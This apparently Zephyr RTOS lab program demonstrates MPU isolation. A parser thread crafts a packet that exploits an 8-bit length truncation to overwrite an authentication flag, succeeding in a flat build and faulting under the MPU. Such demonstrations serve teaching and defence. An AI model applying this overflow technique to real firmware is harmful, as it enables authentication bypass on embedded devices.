#include <zephyr/kernel.h>
#include <zephyr/sys/printk.h>
#include <zephyr/sys/libc-hooks.h>
#include <zephyr/app_memory/app_memdomain.h>
#include <stdbool.h>
#include <stdint.h>
#include <string.h>

#include "auth.h"
#include "parser.h"

#define ARM_MPU_CTRL_ADDR 0xE000ED94UL
#define PARSER_STACK_SIZE 2048

#ifdef CONFIG_USERSPACE
static struct k_mem_domain parser_domain;
#endif

static struct k_thread parser_thread_data;
K_THREAD_STACK_DEFINE(parser_stack, PARSER_STACK_SIZE);

static void parser_entry(void *p1, void *p2, void *p3)
{
	ARG_UNUSED(p2);
	ARG_UNUSED(p3);

	const uint8_t legal_payload[4] = { 0x41, 0x42, 0x43, 0x44 };
	uint8_t attack_payload[256] = { 0 };

	attack_payload[0] = (uint8_t)true;

	/* 1. Legal packet inside rx_buf (always succeeds) */
	parse_packet(0, sizeof(legal_payload), legal_payload);
	printk("parser: legal write to rx_buf (%p) ok\n", (void *)rx_buf);

	/*
	 * 2. Crafted packet exploiting the 8-bit truncation in parse_packet():
	 *    Compute offset = &g_auth.unlocked - rx_buf (known from static firmware
	 *    layout on a no-ASLR MCU) and pick len so (uint8_t)(offset + len) <= 32.
	 */
	uintptr_t target_addr = (uintptr_t)p1;
	uintptr_t buf_addr = (uintptr_t)rx_buf;
	uint16_t offset = (uint16_t)(target_addr - buf_addr);
	uint8_t low = (uint8_t)(offset & 0xFFU);
	uint8_t len = (low < sizeof(rx_buf)) ? 1U : (uint8_t)(256U - low);

	printk("parser: crafted write offset=0x%04x len=%u (end=%u <= %zu) -> %p\n",
	       (unsigned int)offset, (unsigned int)len,
	       (unsigned int)(uint8_t)(offset + len), sizeof(rx_buf), p1);

	/*
	 * - Scenario 1A (Flat): Succeeds silently -> g_auth.unlocked becomes true.
	 * - Scenario 1B (MPU):  Trapped by ARMv8-M MPU -> MemManage Fault
	 *                       (SCB->CFSR.DACCVIOL=1, SCB->MMFAR=&g_auth.unlocked).
	 */
	parse_packet(offset, len, attack_payload);

	printk("parser: crafted write returned\n");
}

int main(void)
{
	uint32_t thread_opts = 0;

#if defined(CONFIG_LAB_MODE_FLAT)
	printk("lab01: flat build (CONFIG_USERSPACE=n)\n");
#elif defined(CONFIG_LAB_MODE_MPU)
	printk("lab01: mpu build (CONFIG_USERSPACE=y, K_USER)\n");
#endif

	printk("main: g_auth.unlocked @ %p (%d)\n",
	       (void *)&g_auth.unlocked, (int)g_auth.unlocked);
	printk("main: rx_buf @ %p\n", (void *)rx_buf);
	printk("main: MPU->CTRL = 0x%08x\n",
	       (unsigned int)*(volatile uint32_t *)ARM_MPU_CTRL_ADDR);

#ifdef CONFIG_USERSPACE
	struct k_mem_partition *parts[] = {
#ifdef Z_LIBC_PARTITION_EXISTS
		&z_libc_partition,
#endif
		&parser_part,
	};

	printk("main: parser_part = 0x%08lx (size %zu)\n",
	       (unsigned long)parser_part.start, (size_t)parser_part.size);
#ifdef Z_LIBC_PARTITION_EXISTS
	printk("main: z_libc_part = 0x%08lx (size %zu)\n",
	       (unsigned long)z_libc_partition.start, (size_t)z_libc_partition.size);
#endif

	k_mem_domain_init(&parser_domain, ARRAY_SIZE(parts), parts);
	thread_opts = K_USER;
#endif

	k_tid_t tid = k_thread_create(&parser_thread_data,
				      parser_stack,
				      K_THREAD_STACK_SIZEOF(parser_stack),
				      parser_entry,
				      (void *)&g_auth.unlocked,
				      NULL,
				      NULL,
				      K_PRIO_PREEMPT(7),
				      thread_opts,
				      K_FOREVER);

#ifdef CONFIG_USERSPACE
	k_mem_domain_add_thread(&parser_domain, tid);
#endif

	k_thread_start(tid);
	k_msleep(200);

	printk("main: g_auth.unlocked = %s (%s)\n",
	       g_auth.unlocked ? "true" : "false",
	       g_auth.unlocked ? "corrupted" : "intact");

	return 0;
}
